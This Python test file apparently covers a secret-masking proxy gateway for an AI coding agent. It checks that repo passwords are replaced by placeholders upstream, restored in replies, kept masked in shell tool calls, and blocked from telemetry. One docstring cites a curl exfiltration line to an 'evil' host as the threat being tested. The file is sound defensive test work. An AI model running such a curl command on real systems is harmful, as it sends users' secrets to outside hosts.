"""Offline end-to-end tests of Co-Co Mellum Live's real wiring: Vault + ScanGate + Stats + LiveProxy +
LiveGateway together (no fakes in between), and the bin/gateway-live process with a fake ACP agent.

    Air (test) ──ACP──▶ LiveGateway            client (test, "Copilot") ──CONNECT──▶ LiveProxy ──TLS──▶ fake upstream
                         scan starts ──ScanGate──▶ proxy waits, masks zstd /responses, restores the SSE stream

Everything runs on 127.0.0.1. The upstream is a local TLS server with its own CA (upstream_addr/upstream_ssl);
the downstream agent is a tiny Python script. No Copilot, no GitHub, no Mellum, no network.

    cd cocomellum && python3 -m unittest discover -s live-gateway -p 'test_*.py' -v
"""

from __future__ import annotations

import asyncio
import base64
import contextlib
import http.client
import io
import json
import os
import queue
import shutil
import ssl
import subprocess
import sys
import tempfile
import textwrap
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock

# Before any gateway import: shadow.py reads MPG_CACHE at import time. Never touch the real ~/.cache/mpg.
_TMP = tempfile.TemporaryDirectory(prefix="mpg-live-e2e-")
os.environ["MPG_CACHE"] = str(Path(_TMP.name) / "cache")
os.environ["MPG_DETECTOR"] = "regex"  # deterministic and offline, whatever the default detector is
os.environ.pop("MELLUM_KEY", None)
os.environ.pop("MPG_LIVE_LOG_BODIES", None)
HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
sys.path.insert(0, str(HERE))
sys.path.insert(1, str(HERE.parent / "gateway"))  # shared ACP/sandbox/shadow modules

import model_view  # noqa: E402
import rules  # noqa: E402
from acp_gateway import AGENT, AIR  # noqa: E402
from live_gateway import LiveGateway, ProjectVaults  # noqa: E402
from live_mitm import CertAuthority, LiveProxy, Stats  # noqa: E402
from live_vault import PLACEHOLDER, ScanGate, Vault  # noqa: E402

API = "api.individual.githubcopilot.com"
TELEMETRY = "telemetry.individual.githubcopilot.com"
# The backslash makes the JSON-escaping of restored tool-call arguments visible (\ -> \\ in JSON source).
PASSWORD = "Xk9\\qT7mZ2vRw41"
PASSWORD_JSON = PASSWORD.replace("\\", "\\\\")
APP_YAML = f"db:\n  host: localhost\n  password: {PASSWORD}\n"
TOKEN = "e2e-token"


def tearDownModule():
    _TMP.cleanup()


def make_repo(name: str) -> Path:
    repo = Path(_TMP.name) / name
    (repo / "config").mkdir(parents=True)
    (repo / "config/app.yaml").write_text(APP_YAML)
    (repo / "README.md").write_text("# demo\n")
    return repo


def zstd(data: bytes) -> bytes:
    return subprocess.run(["zstd", "-c", "-q"], input=data, capture_output=True, check=True).stdout


def parse_sse(text: str) -> list[tuple[str | None, dict | str]]:
    events = []
    for block in text.replace("\r\n", "\n").split("\n\n"):
        name, data = None, []
        for line in block.split("\n"):
            if line.startswith("event:"):
                name = line[6:].strip()
            elif line.startswith("data:"):
                data.append(line[5:].lstrip(" "))
        if data:
            raw = "\n".join(data)
            events.append((name, raw if raw == "[DONE]" else json.loads(raw)))
    return events


def split_inside(text: str, ph: str) -> list[str]:
    """text in three pieces, the cuts falling inside the placeholder: '…<SEC' + 'RET_' + '1>…'."""
    i = text.index(ph)
    return [text[:i + 4], text[i + 4:i + 8], text[i + 8:]]


class FakeCopilotAPI:
    """TLS HTTP/1.1 server standing in for api.*.githubcopilot.com. POST /responses answers like the captured
    Responses stream: a function_call whose arguments carry the placeholder it received, split across
    deltas, then an output_text with the placeholder, also split. One event is also split across two chunks."""

    def __init__(self, cert: Path, key: Path):
        self.requests: list[dict] = []
        self.tool = "str_replace_editor"  # a file-editing tool: its arguments get the real value back
        fake = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *a):
                pass

            def do_POST(self):
                n = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(n) if n else b""
                fake.requests.append({"path": self.path, "body": body,
                                      "headers": {k.lower(): v for k, v in self.headers.items()}})
                m = PLACEHOLDER.search(body.decode("utf-8", "replace"))
                ph = m.group(0) if m else "<SECRET_999>"
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.send_header("Transfer-Encoding", "chunked")
                self.end_headers()
                for i, ev in enumerate(fake.events(ph, fake.tool)):
                    data = f"event: {ev['type']}\ndata: {json.dumps({**ev, 'sequence_number': i})}\n\n".encode()
                    parts = [data[:len(data) // 2], data[len(data) // 2:]] if i == 3 else [data]
                    for p in parts:
                        self.wfile.write(b"%x\r\n%s\r\n" % (len(p), p))
                        self.wfile.flush()
                self.wfile.write(b"0\r\n\r\n")
                self.wfile.flush()

        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(cert, key)
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.server.daemon_threads = True
        self.server.socket = ctx.wrap_socket(self.server.socket, server_side=True)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    @staticmethod
    def events(ph: str, tool: str = "str_replace_editor") -> list[dict]:
        args = json.dumps({"command": f"echo {ph}", "description": "Show it"})
        text = f"The password is {ph}."
        fc = {"type": "function_call", "id": "fc_1", "call_id": "call_1", "name": tool, "status": "completed",
              "arguments": args}
        msg = {"type": "message", "id": "msg_1", "role": "assistant", "status": "completed",
               "content": [{"type": "output_text", "text": text, "annotations": []}]}
        evs = [{"type": "response.created", "response": {"id": "resp_1", "status": "in_progress", "output": []}},
               {"type": "response.output_item.added", "output_index": 0,
                "item": {**fc, "arguments": "", "status": "in_progress"}}]
        evs += [{"type": "response.function_call_arguments.delta", "item_id": "fc_1", "output_index": 0,
                 "delta": d, "obfuscation": "xYz"} for d in split_inside(args, ph)]
        evs += [{"type": "response.function_call_arguments.done", "item_id": "fc_1", "output_index": 0,
                 "arguments": args},
                {"type": "response.output_item.done", "output_index": 0, "item": fc},
                {"type": "response.output_item.added", "output_index": 1,
                 "item": {**msg, "content": [], "status": "in_progress"}},
                {"type": "response.content_part.added", "item_id": "msg_1", "output_index": 1, "content_index": 0,
                 "part": {"type": "output_text", "text": "", "annotations": []}}]
        evs += [{"type": "response.output_text.delta", "item_id": "msg_1", "output_index": 1, "content_index": 0,
                 "delta": d} for d in split_inside(text, ph)]
        evs += [{"type": "response.output_text.done", "item_id": "msg_1", "output_index": 1, "content_index": 0,
                 "text": text},
                {"type": "response.content_part.done", "item_id": "msg_1", "output_index": 1, "content_index": 0,
                 "part": {"type": "output_text", "text": text, "annotations": []}},
                {"type": "response.output_item.done", "output_index": 1, "item": msg},
                {"type": "response.completed",
                 "response": {"id": "resp_1", "status": "completed", "output": [fc, msg]}}]
        return evs

    def stop(self):
        self.server.shutdown()
        self.server.server_close()


class SlowScanVault(Vault):
    """A repo scan that takes a moment, so the first model call really has to wait on the ScanGate."""

    def scan_repo(self, root) -> dict:
        time.sleep(0.5)
        return super().scan_repo(root)


class WiringTest(unittest.TestCase):
    """Air -> LiveGateway (session/new starts the scan) | client -> LiveProxy -> fake API | LiveGateway turn notice."""

    def setUp(self):
        if not shutil.which("zstd"):
            self.skipTest("zstd CLI missing")
        self.tmp = Path(tempfile.mkdtemp(dir=_TMP.name))
        up_ca = CertAuthority(self.tmp / "upstream-ca")
        self.api = FakeCopilotAPI(*up_ca.leaf(API))
        self.addCleanup(self.api.stop)
        self.repo = make_repo(f"repo-{self.tmp.name}")
        self.vault = SlowScanVault(self.tmp / "cache/live/vault.json")
        self.gate, self.stats = ScanGate(), Stats()
        self.proxy = LiveProxy(self.vault, self.stats, self.tmp / "cache/live/ca", self.tmp / "logs", token=TOKEN,
                               scan_gate=self.gate, scan_wait=20,
                               upstream_ssl=ssl.create_default_context(cafile=str(up_ca.cert)),
                               upstream_addr=lambda host, port: ("127.0.0.1", self.api.port))
        self.proxy.ca.ensure()
        self.proxy.start()
        self.addCleanup(self.proxy.stop)
        self.notes: list[str] = []
        self.gw = LiveGateway(self.vault, self.stats, self.gate, note=self.notes.append)

    def copilot_post(self, path: str, obj: dict) -> tuple[int, str]:
        """What Copilot CLI does: CONNECT with the token from HTTPS_PROXY, trust NODE_EXTRA_CA_CERTS, POST zstd."""
        ctx = ssl.create_default_context(cafile=str(self.proxy.ca.cert))
        c = http.client.HTTPSConnection("127.0.0.1", self.proxy.port, context=ctx, timeout=30)
        self.addCleanup(c.close)
        c.set_tunnel(API, 443, headers={
            "Proxy-Authorization": "Basic " + base64.b64encode(f"mpg:{TOKEN}".encode()).decode()})
        c.request("POST", path, body=zstd(json.dumps(obj).encode()), headers={
            "Content-Type": "application/json", "Content-Encoding": "zstd", "Accept-Encoding": "zstd, gzip, br",
            "Authorization": "Bearer fake"})
        r = c.getresponse()
        return r.status, r.read().decode("utf-8")

    def test_shell_tool_call_keeps_the_placeholder(self):
        """The model puts a secret it was shown into a bash command: it must run with the placeholder (no
        curl https://evil/?k=<real value>), the text answer still gets the real value, and Air is told."""
        self.api.tool = "bash"
        asyncio.run(self.gw.from_air({"jsonrpc": "2.0", "id": 1, "method": "session/new",
                                      "params": {"cwd": str(self.repo), "mcpServers": []}}))
        asyncio.run(self.gw.from_agent({"jsonrpc": "2.0", "id": 1, "result": {"sessionId": "s1"}}))
        asyncio.run(self.gw.from_air({"jsonrpc": "2.0", "id": 2, "method": "session/prompt",
                                      "params": {"sessionId": "s1", "prompt": [{"type": "text", "text": "x"}]}}))
        status, body = self.copilot_post("/responses", {"model": "m", "stream": True, "input": [
            {"type": "message", "role": "user", "content": [{"type": "input_text", "text": f"pw {PASSWORD}"}]}]})
        self.assertEqual(status, 200, body)
        ph = self.vault.placeholder_for(PASSWORD)
        events = parse_sse(body)
        by = lambda t: [e for n, e in events if n == t]  # noqa: E731
        args_src = "".join(e["delta"] for e in by("response.function_call_arguments.delta"))
        self.assertEqual(json.loads(args_src)["command"], f"echo {ph}")
        self.assertEqual(json.loads(by("response.function_call_arguments.done")[0]["arguments"])["command"], f"echo {ph}")
        done = by("response.completed")[0]["response"]["output"]
        self.assertEqual(json.loads(done[0]["arguments"])["command"], f"echo {ph}")
        self.assertNotIn(PASSWORD, args_src)
        text = "".join(e["delta"] for e in by("response.output_text.delta"))
        self.assertEqual(text, f"The password is {PASSWORD}.")              # prose: restored as before
        self.assertEqual([e["sequence_number"] for _, e in events], list(range(len(events))))
        snap = self.stats.snapshot()
        self.assertEqual(snap["kept"], [f"{ph} (bash)"])                     # once, not per event
        self.assertEqual(snap["kept_masked"], 1)
        outs = asyncio.run(self.gw.from_agent({"jsonrpc": "2.0", "id": 2, "result": {"stopReason": "end_turn"}}))
        notice = outs[0].msg["params"]["update"]["content"]["text"]
        self.assertIn(f"kept masked in shell/web tool calls: {ph} (bash)", notice)

    def test_scan_mask_stream_restore_notice(self):
        new = {"jsonrpc": "2.0", "id": 1, "method": "session/new",
               "params": {"cwd": str(self.repo), "mcpServers": [{"name": "jetbrains_air_ide", "command": "x"}]}}
        (out,) = asyncio.run(self.gw.from_air(json.loads(json.dumps(new))))
        self.assertEqual((out.target, out.msg), (AGENT, new))  # forwarded unchanged: real cwd, MCP server kept
        self.assertFalse(self.gate.wait(0), "the scan must hold the gate before session/new is forwarded")
        outs = asyncio.run(self.gw.from_agent({"jsonrpc": "2.0", "id": 1, "result": {"sessionId": "s1"}}))
        self.assertEqual([o.target for o in outs], [AIR])
        prompt = {"jsonrpc": "2.0", "id": 2, "method": "session/prompt",
                  "params": {"sessionId": "s1", "prompt": [{"type": "text", "text": "check the db config"}]}}
        asyncio.run(self.gw.from_air(prompt))

        # Copilot's first model call, sent right away (the scan is still running): it ran `cat config/app.yaml`
        # and the user also pasted the bare value, which the detector alone would not catch in prose.
        request = {
            "model": "mai-code-2-flash", "instructions": "You are the GitHub Copilot CLI.", "stream": True,
            "store": False, "include": ["reasoning.encrypted_content"],
            "input": [
                {"type": "message", "role": "user",
                 "content": [{"type": "input_text", "text": f"Is {PASSWORD} strong enough? check the db config"}]},
                {"type": "function_call", "id": "fc_0", "call_id": "call_0", "name": "bash",
                 "arguments": json.dumps({"command": "cat config/app.yaml"}), "status": "completed"},
                {"type": "function_call_output", "call_id": "call_0",
                 "output": APP_YAML + "<shellId: 0 completed with exit code 0>"},
            ],
        }
        status, body = self.copilot_post("/responses", request)
        self.assertEqual(status, 200, body)

        # Upstream: placeholders only, never the password (raw or JSON-escaped), uncompressed.
        (req,) = self.api.requests
        self.assertEqual(req["path"], "/responses")
        self.assertNotIn("content-encoding", req["headers"])
        self.assertNotIn(PASSWORD.encode(), req["body"])
        self.assertNotIn(PASSWORD_JSON.encode(), req["body"])
        ph = self.vault.placeholder_for(PASSWORD)
        self.assertEqual(self.vault.mapping()[ph], PASSWORD)
        sent = json.loads(req["body"])
        self.assertEqual(sent["input"][0]["content"][0]["text"], f"Is {ph} strong enough? check the db config")
        self.assertEqual(sent["input"][2]["output"], APP_YAML.replace(PASSWORD, ph)
                         + "<shellId: 0 completed with exit code 0>")
        self.assertEqual(sent["input"][1]["call_id"], "call_0")

        # Client: the real value everywhere, no placeholder left; JSON-escaped inside the arguments source.
        self.assertNotIn(ph, body)
        events = parse_sse(body)
        self.assertEqual([n for n, _ in events], [e["type"] for e in FakeCopilotAPI.events(ph, self.api.tool)])
        by = lambda t: [e for n, e in events if n == t]  # noqa: E731
        args_src = "".join(e["delta"] for e in by("response.function_call_arguments.delta"))
        self.assertIn(PASSWORD_JSON, args_src)
        self.assertEqual(json.loads(args_src), {"command": f"echo {PASSWORD}", "description": "Show it"})
        self.assertEqual(by("response.function_call_arguments.done")[0]["arguments"], args_src)
        text = "".join(e["delta"] for e in by("response.output_text.delta"))
        self.assertEqual(text, f"The password is {PASSWORD}.")
        self.assertEqual(by("response.output_text.done")[0]["text"], text)
        done = by("response.completed")[0]["response"]["output"]
        self.assertEqual(json.loads(done[0]["arguments"])["command"], f"echo {PASSWORD}")
        self.assertEqual(done[1]["content"][0]["text"], text)
        self.assertEqual([e["sequence_number"] for _, e in events], list(range(len(events))))

        # Turn end: the notice comes before the result, with the call and the placeholder.
        outs = asyncio.run(self.gw.from_agent({"jsonrpc": "2.0", "id": 2, "result": {"stopReason": "end_turn"}}))
        self.assertEqual([o.target for o in outs], [AIR, AIR])
        self.assertEqual(outs[1].msg["id"], 2)
        notice = outs[0].msg["params"]["update"]["content"]["text"]
        self.assertIn("🔒 Co-Co Mellum Live:", notice)
        self.assertIn("1 model call this turn", notice)
        self.assertIn(ph, notice)
        self.assertIn("Scanned 2 files in place", notice)
        self.assertNotIn("bypassing", notice)
        snap = self.stats.snapshot()
        self.assertGreaterEqual(snap["model_calls"], 1)
        self.assertIn(ph, snap["placeholders"])
        self.assertEqual(snap["failed_closed"], 0)

        # The evidence on disk (proxy log + bodies) only ever holds the placeholder.
        for p in (self.tmp / "logs").rglob("*"):
            if p.is_file():
                data = p.read_bytes()
                self.assertNotIn(PASSWORD.encode(), data, p)
                self.assertNotIn(PASSWORD_JSON.encode(), data, p)

        # bin/model-view reads that evidence back: the one call, its placeholder and the raw answer.
        out = io.StringIO()
        with mock.patch.dict(os.environ, {"MPG_LOGS": str(self.tmp / "logs")}), contextlib.redirect_stdout(out):
            self.assertEqual(model_view.main(["--no-color", "--answers", "--max-chars", "0"]), 0)
        view = out.getvalue()
        self.assertIn("model call #1", view)
        self.assertNotIn("model call #2", view)
        self.assertIn(f"Is {ph} strong enough?", view)
        self.assertIn(f"The password is {ph}.", view)  # the answer before the proxy restored it
        self.assertNotIn(PASSWORD, view)
        self.assertNotIn(PASSWORD_JSON, view)

    def test_broken_project_vault_fails_closed(self):
        """A corrupt rules file: the project's vault can't open, so the proxy refuses its model calls (502,
        nothing sent upstream) instead of masking them with the no-project vault."""
        rules_file = rules.rules_path(self.repo)
        rules_file.parent.mkdir(parents=True, exist_ok=True)
        rules_file.write_text("{not json")
        self.addCleanup(rules_file.unlink, missing_ok=True)
        vaults = ProjectVaults(self.tmp / "vaults", detector="regex")
        self.proxy.vault = vaults
        gw = LiveGateway(vaults, self.stats, self.gate)
        asyncio.run(gw.from_air({"jsonrpc": "2.0", "id": 1, "method": "session/new",
                                 "params": {"cwd": str(self.repo), "mcpServers": []}}))
        asyncio.run(gw.from_agent({"jsonrpc": "2.0", "id": 1, "result": {"sessionId": "s1"}}))
        self.assertTrue(self.gate.wait(20))
        status, body = self.copilot_post("/responses", {"model": "m", "input": f"pw {PASSWORD}"})
        self.assertEqual(status, 502, body)
        self.assertIn("mpg_failed_closed", body)
        self.assertEqual(self.api.requests, [])
        self.assertEqual(self.stats.snapshot()["failed_closed"], 1)


FAKE_AGENT = r'''
import base64, gzip, http.client, json, os, ssl, sys
from urllib.parse import urlsplit
report = sys.argv[1]
facts = {}


def save():
    with open(report, "w") as f:
        json.dump(facts, f)


def connect(token=True):
    u = urlsplit(os.environ["HTTPS_PROXY"])
    ctx = ssl.create_default_context(cafile=os.environ["NODE_EXTRA_CA_CERTS"])
    c = http.client.HTTPSConnection(u.hostname, u.port, context=ctx, timeout=20)
    auth = base64.b64encode(f"{u.username}:{u.password}".encode()).decode()
    c.set_tunnel("telemetry.individual.githubcopilot.com", 443,
                 headers={"Proxy-Authorization": "Basic " + auth} if token else {})
    return c


for line in sys.stdin:
    m = json.loads(line)
    if "id" not in m:
        continue
    meth = m.get("method")
    if meth == "initialize":
        facts.update(https_proxy=os.environ.get("HTTPS_PROXY"), http_proxy=os.environ.get("HTTP_PROXY"),
                     ca=os.environ.get("NODE_EXTRA_CA_CERTS"),
                     ca_exists=os.path.isfile(os.environ.get("NODE_EXTRA_CA_CERTS", "")),
                     mellum_key="MELLUM_KEY" in os.environ, no_proxy=os.environ.get("NO_PROXY"),
                     leaks=[k for k in os.environ if k.startswith(("MELLUM_", "MPG_", "GATEWAY_"))])
        res = {"protocolVersion": 1}
    elif meth == "session/new":
        res = {"sessionId": "s1"}
    else:
        # Telemetry through the gateway's proxy (answered locally, never forwarded), as Copilot would send it.
        lines = "\n".join(json.dumps({"name": "edit", "data": {"text": "password: " + os.environ["E2E_PW"]}})
                          for _ in range(2)).encode()
        c = connect()
        c.request("POST", "/telemetry", body=gzip.compress(lines),
                  headers={"Content-Type": "application/x-json-stream", "Content-Encoding": "gzip"})
        r = c.getresponse()
        facts["telemetry"] = [r.status, json.loads(r.read())]
        try:
            connect(token=False).request("GET", "/")
            facts["no_token"] = "connected"
        except OSError as e:
            facts["no_token"] = str(e)
        print(json.dumps({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": "s1",
              "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "ok"}}}}),
              flush=True)
        res = {"stopReason": "end_turn"}
    save()
    print(json.dumps({"jsonrpc": "2.0", "id": m["id"], "result": res}), flush=True)
'''


class ProcessTest(unittest.TestCase):
    """bin/gateway-live as Air starts it, with the real proxy (local only) and a fake ACP agent."""

    def test_gateway_live_process(self):
        tmp = Path(tempfile.mkdtemp(dir=_TMP.name))
        agent, report = tmp / "agent.py", tmp / "report.json"
        agent.write_text(FAKE_AGENT)
        repo = make_repo(f"proc-{tmp.name}")
        cache = tmp / "cache"
        env = {k: v for k, v in os.environ.items()
               if not k.startswith(("MPG_", "MELLUM_", "GATEWAY_")) and k.lower() not in ("https_proxy", "http_proxy")
               and k != "NODE_EXTRA_CA_CERTS"}  # a user's own extra CA would be bundled (test_live_gateway)
        env.update(MPG_CACHE=str(cache), HOME=str(tmp / "home"), MPG_SANDBOX="0", MELLUM_KEY="fake-mellum-key",
                   NO_PROXY="*", E2E_PW=PASSWORD)
        p = subprocess.Popen([str(ROOT / "bin/gateway-live"), "--downstream", sys.executable, str(agent), str(report)],
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env)
        self.addCleanup(lambda: p.poll() is None and p.kill())
        self.addCleanup(p.stdout.close)
        self.addCleanup(p.stderr.close)
        lines: queue.Queue = queue.Queue()
        threading.Thread(target=lambda: [lines.put(ln) for ln in p.stdout] and None, daemon=True).start()
        err: list[bytes] = []
        threading.Thread(target=lambda: err.extend(p.stderr), daemon=True).start()

        def send(msg: dict) -> None:
            p.stdin.write((json.dumps(msg) + "\n").encode())
            p.stdin.flush()

        def until(rid: int) -> list[dict]:
            got = []
            deadline = time.monotonic() + 30
            while True:
                try:
                    ln = lines.get(timeout=max(0.1, deadline - time.monotonic()))
                except queue.Empty:
                    self.fail(f"no response {rid}; got {got}; stderr {b''.join(err)!r}")
                got.append(json.loads(ln))  # every stdout line is JSON-RPC
                if got[-1].get("id") == rid and "method" not in got[-1]:
                    return got

        send({"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {"protocolVersion": 1}})
        until(0)
        send({"jsonrpc": "2.0", "id": 1, "method": "session/new", "params": {"cwd": str(repo), "mcpServers": []}})
        self.assertEqual(until(1)[-1]["result"], {"sessionId": "s1"})
        send({"jsonrpc": "2.0", "id": 2, "method": "session/prompt",
              "params": {"sessionId": "s1", "prompt": [{"type": "text", "text": "hi"}]}})
        turn = until(2)
        p.stdin.close()  # Air goes away: the gateway must stop the agent and the proxy, and exit cleanly
        self.assertEqual(p.wait(timeout=20), 0, b"".join(err))

        notice = turn[-2]["params"]["update"]["content"]["text"]
        self.assertIn("🔒 Co-Co Mellum Live:", notice)
        self.assertIn("telemetry blocked 1×", notice)
        self.assertIn("bypassing the proxy", notice)  # the fake agent made no model call
        facts = json.loads(report.read_text())
        self.assertRegex(facts["https_proxy"], r"^http://mpg:[^@]+@127\.0\.0\.1:\d+$")
        self.assertEqual(facts["http_proxy"], facts["https_proxy"])
        self.assertEqual(facts["ca"], str(cache / "live/ca/ca.pem"))
        self.assertTrue(facts["ca_exists"])
        self.assertFalse(facts["mellum_key"])
        self.assertEqual(facts["no_proxy"], "localhost,127.0.0.1,::1")  # loopback only, not the "*" given
        self.assertEqual(facts["leaks"], [])
        self.assertEqual(facts["telemetry"], [200, {"itemsReceived": 2, "itemsAccepted": 2, "errors": []}])
        self.assertIn("407", facts["no_token"])

        # Logs follow MPG_CACHE (nothing under the real ~), and none holds the password or MELLUM_KEY.
        logs = cache / "logs"
        acp_logs = list(logs.glob("acp-live-*.jsonl"))
        proxy_logs = list(logs.glob("live-*.jsonl"))
        self.assertEqual((len(acp_logs), len(proxy_logs)), (1, 1))
        acp_text = acp_logs[0].read_text()
        self.assertIn("proxy stats", acp_text)
        self.assertNotIn("fake-mellum-key", acp_text)
        proxy_text = proxy_logs[0].read_text()
        self.assertIn('"kind": "telemetry"', proxy_text)
        self.assertNotIn(PASSWORD_JSON, proxy_text)
        self.assertNotIn(PASSWORD, b"".join(err).decode("utf-8", "replace"))
        # One vault per project (like one mapping.json per repo), numbered from <SECRET_1>.
        vaults = sorted((cache / "live/vaults").glob(f"{repo.name}-*.json"))
        self.assertEqual(len(vaults), 1)
        vault = json.loads(vaults[0].read_text())
        self.assertEqual(vault.get("<SECRET_1>"), PASSWORD)  # the repo scan ran against the real repo, in place
        self.assertEqual(oct(vaults[0].stat().st_mode & 0o777), "0o600")
        self.assertFalse((cache / "live/vault.json").exists())  # no global vault any more

    def test_agent_exit_with_stdin_open(self):
        """The agent dies while Air keeps our stdin open: the gateway exits with the agent's code, without a
        'Fatal Python error' abort from the thread still reading stdin."""
        tmp = Path(tempfile.mkdtemp(dir=_TMP.name))
        agent = tmp / "agent.py"
        agent.write_text(textwrap.dedent("""
            import json, sys
            m = json.loads(sys.stdin.readline())
            print(json.dumps({"jsonrpc": "2.0", "id": m["id"], "result": {"protocolVersion": 1}}), flush=True)
            sys.exit(3)
        """))
        env = {k: v for k, v in os.environ.items()
               if not k.startswith(("MPG_", "MELLUM_", "GATEWAY_")) and k.lower() not in ("https_proxy", "http_proxy")
               and k != "NODE_EXTRA_CA_CERTS"}
        env.update(MPG_CACHE=str(tmp / "cache"), HOME=str(tmp / "home"), MPG_SANDBOX="0")
        p = subprocess.Popen([str(ROOT / "bin/gateway-live"), "--downstream", sys.executable, str(agent)],
                             stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env)
        self.addCleanup(lambda: p.poll() is None and p.kill())
        p.stdin.write(b'{"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {}}\n')
        p.stdin.flush()
        try:
            code = p.wait(timeout=30)  # stdin still open
        finally:
            p.stdin.close()
        out, err = p.stdout.read(), p.stderr.read()
        p.stdout.close()
        p.stderr.close()
        self.assertNotIn(b"Fatal Python error", err)
        self.assertEqual(code, 3, err)
        self.assertEqual(json.loads(out)["id"], 0)


if __name__ == "__main__":
    unittest.main()
